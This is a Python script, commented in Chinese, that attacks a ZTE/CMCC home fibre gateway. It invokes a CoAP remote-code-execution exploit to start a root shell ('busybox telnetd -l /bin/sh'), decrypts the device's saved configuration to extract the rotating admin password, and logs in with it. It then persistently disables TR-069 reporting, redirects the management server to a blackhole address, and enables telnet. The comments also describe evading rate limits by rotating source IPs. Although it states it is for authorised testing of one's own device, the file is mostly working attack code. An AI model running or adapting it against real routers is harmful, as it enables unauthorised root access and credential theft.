#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""一键链路 2: 关闭 TR-069 上报 + 开启官方 Telnet (持久化写库, 不杀进程)。

路线 (参考 Viper-Boss/zte-f7610m0-coap-rce-research 的整改思路):
  - 不杀 tr69c (有监督进程会自愈, OSGi 看门狗会重建), 而是"改它的信息":
      ManagementServer.PeriodicInformEnable = 0
      ManagementServer.URL                  = http://127.0.0.1:9/<占位>   (黑洞地址)
      ServiceManage.TelnetEnable            = 1                            (官方 root 级开关)
  - 走 /setHbusData (hbus://mdm/... msgType 212) 写真配置库 -> tablesd 落盘
    lastgood.xml, 重启不回滚。Web 层的 /setObjs 端点在本固件返回 404 (被封),
    不要用。

会话规律 (踩坑总结, 必读):
  - hghttpd keep-alive 空闲约 4s 即掐连接 -> 每个请求用全新 TCP 连接
  - 每个登录会话大约只能承载 3~4 个请求, 之后静默失效
  - 同一来源 IP 连续打 Web 会触发静默丢包 (lgDevice 返回 200 + CL:0)
    -> Windows 下可用 netsh 给网卡加临时别名换源, 每次登录换一个
  - CMCCAdmin 超密是动态轮换的 (重启后旧密失效); 错误密码表现为静默 CL:0
    而不是报错。本脚本默认先从配置快照自动提取当前超密。

用法:
  python ont_tr069_off.py --src-ip 192.168.1.95            # 自动提取超密并写入
  python ont_tr069_off.py --src-ip 192.168.1.95 --pwd XXX  # 手动指定超密
仅用于自有设备授权测试。
"""
import sys, time, json, re, hashlib, http.client, urllib.request
from ont_coap import rce
from ont_telnet import Telnet

HOST = "192.168.1.1"
MS_PATH = "hbus://mdm/InternetGatewayDevice.ManagementServer."
SM_PATH = "hbus://mdm/InternetGatewayDevice.DeviceInfo.X_CMCC_ServiceManage."
ACS_BLACKHOLE = "http://127.0.0.1:9/RMS"


def make_conn(src_ip):
    SRC = (src_ip, 0)

    class C(http.client.HTTPConnection):
        def __init__(self, host, timeout=None):
            http.client.HTTPConnection.__init__(self, host, timeout=timeout, source_address=SRC)
    return C


def extract_admin_pwd():
    """通过 telnet 从启动快照提取当前超密 (aucTeleAccountPassword)。"""
    r = rce("/bin/busybox telnetd -l /bin/sh -p 2323; echo UP")
    if r is None:
        raise SystemExit("[!] CoAP 无响应, 重试")
    time.sleep(2)
    t = Telnet(host=HOST, port=2323, timeout=6)
    t.read_until(timeout=8)
    t.cmd("cd /tmp; /bin/busybox rm -f lg.gz lg; /bin/busybox cp -f /config/work/lastgood.xml /tmp/lg.gz;"
          " /bin/busybox gzip -d -f /tmp/lg.gz; /bin/busybox tar -xf /tmp/lg -C /tmp", timeout=10)
    out = t.cmd('X=/tmp/tmp/.lastgood_decrypt.xml; /bin/busybox grep -a -o '
                '"Name=\\"aucTeleAccountPassword\\" Value=\\"[^\\"]*\\"" $X', marker=b"$ ", timeout=8)
    t.close()
    m = re.search(r'Value="([^"]+)"', out)
    if not m:
        raise SystemExit("[!] 未能从快照提取超密, 用 --pwd 手动指定")
    return m.group(1)


def login(conn_cls, pwd):
    r = urllib.request.urlopen(f"http://{HOST}/getChallengeStr", timeout=10)
    buf = r.read()
    key, iv, ct = buf[:32], buf[32:48], buf[48:]
    from Crypto.Cipher import AES
    ctr = AES.new(key, AES.MODE_CTR, nonce=b"", initial_value=iv)
    ch = json.loads(ctr.decrypt(ct).decode("utf-8", "replace"))["challenge"]
    rc = hashlib.md5((ch + ":" + pwd).encode()).hexdigest()
    append = "UTestMisc=CMCCAdmin&responseChallenge=" + rc
    ctr2 = AES.new(ch.encode(), AES.MODE_CTR, nonce=b"", initial_value=ch[:16].encode())
    body = ctr2.encrypt(append.encode())
    c = conn_cls(HOST, timeout=15)
    c.request("POST", "/lgDevice", body=body, headers={
        "Content-Type": "application/octet-stream", "Accept": "application/json",
        "Referer": f"http://{HOST}/login.html"})
    resp = c.getresponse()
    b = resp.read()
    ck = (resp.getheader("Set-Cookie") or "").split(";")[0]
    c.close()
    print("[login]", b[:100])
    if b'"errorCode":\t0' not in b and b'"errorCode": 0' not in b:
        raise SystemExit("[!] 登录失败 (CL:0 通常是限流或密码错; 换 src-ip 或重新提取超密)")
    return ck


def set_hbus(conn_cls, ck, path, para):
    """每个请求全新 TCP 连接, 避开 keep-alive 空闲超时。"""
    c = conn_cls(HOST, timeout=20)
    body = json.dumps({"path": path, "para": para}).encode()
    c.request("POST", f"/setHbusData?path={path}&msgType=212&waitTimeoutMs=5000",
              body=body, headers={"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
                                  "Accept": "application/json", "Cookie": ck,
                                  "Referer": f"http://{HOST}/"})
    r = c.getresponse()
    b = r.read()
    c.close()
    print(f"[SET {path.split('/')[-2]}.{list(para)[0]}] HTTP {r.status} {b[:160]!r}")
    return r.status


def get_hbus(conn_cls, ck, path):
    c = conn_cls(HOST, timeout=20)
    c.request("GET", f"/getHbusData?path={path}&msgType=211&waitTimeoutMs=5000",
              headers={"Accept": "application/json", "Cookie": ck,
                       "Referer": f"http://{HOST}/"})
    r = c.getresponse()
    b = r.read()
    c.close()
    print(f"[GET {path.split('/')[-2]}] HTTP {r.status} len={len(b)}")
    return b


def verify_persisted():
    """在设备端解开落盘快照, 确认三项写入已持久化。"""
    t = Telnet(host=HOST, port=2323, timeout=6)
    t.read_until(timeout=8)
    t.cmd("cd /tmp; /bin/busybox rm -f lg2.gz lg2; /bin/busybox cp -f /config/work/lastgood.xml /tmp/lg2.gz;"
          " /bin/busybox gzip -d -f /tmp/lg2.gz; /bin/busybox tar -xf /tmp/lg2 -C /tmp", timeout=10)
    out = t.cmd('X=/tmp/tmp/.lastgood_decrypt.xml; '
                '/bin/busybox grep -a -o "ucPeriodicInformEnable\\" Value=\\"[^\\"]*\\"" $X; '
                '/bin/busybox grep -a -o "aucAcsUrl\\" Value=\\"[^\\"]*\\"" $X; '
                '/bin/busybox grep -a -o "ucTelnetEnable\\" Value=\\"[^\\"]*\\"" $X',
                marker=b"$ ", timeout=10)
    t.close()
    print("[持久化验证] (lastgood.xml 落盘值)")
    for line in out.replace("\r", "").split("\n"):
        if "Value=" in line:
            print("   ", line.strip())


def main():
    src_ip = "192.168.1.95"
    pwd = None
    args = sys.argv[1:]
    for i, a in enumerate(args):
        if a == "--src-ip":
            src_ip = args[i + 1]
        elif a == "--pwd":
            pwd = args[i + 1]

    conn_cls = make_conn(src_ip)

    print("[1] 提取当前超密 ...")
    pwd = pwd or extract_admin_pwd()
    print("    提取成功 (值不回显)")

    print("[2] CMCCAdmin 登录 ...")
    ck = login(conn_cls, pwd)

    print("[3] 写入配置 (真库持久化) ...")
    time.sleep(2)
    set_hbus(conn_cls, ck, MS_PATH, {"PeriodicInformEnable": "0"})
    time.sleep(8)
    set_hbus(conn_cls, ck, MS_PATH, {"URL": ACS_BLACKHOLE})
    time.sleep(8)
    set_hbus(conn_cls, ck, SM_PATH, {"TelnetEnable": "1"})
    time.sleep(8)

    print("[4] 会话内回读 ...")
    try:
        get_hbus(conn_cls, ck, MS_PATH)
        time.sleep(6)
        get_hbus(conn_cls, ck, SM_PATH)
    except Exception as e:
        print("    (会话配额耗尽属正常现象, 以落盘验证为准)")

    print("[5] 落盘持久化验证 ...")
    verify_persisted()
    print("\n[DONE] tr69c 进程仍在运行但已无法上报; 官方 telnet :23 开启, 重启后由 appm 自动拉起。")
    print("       凭据见 ServiceManage (TelnetUserName/TelnetPassword 字段)。")
    return 0


if __name__ == "__main__":
    sys.exit(main())
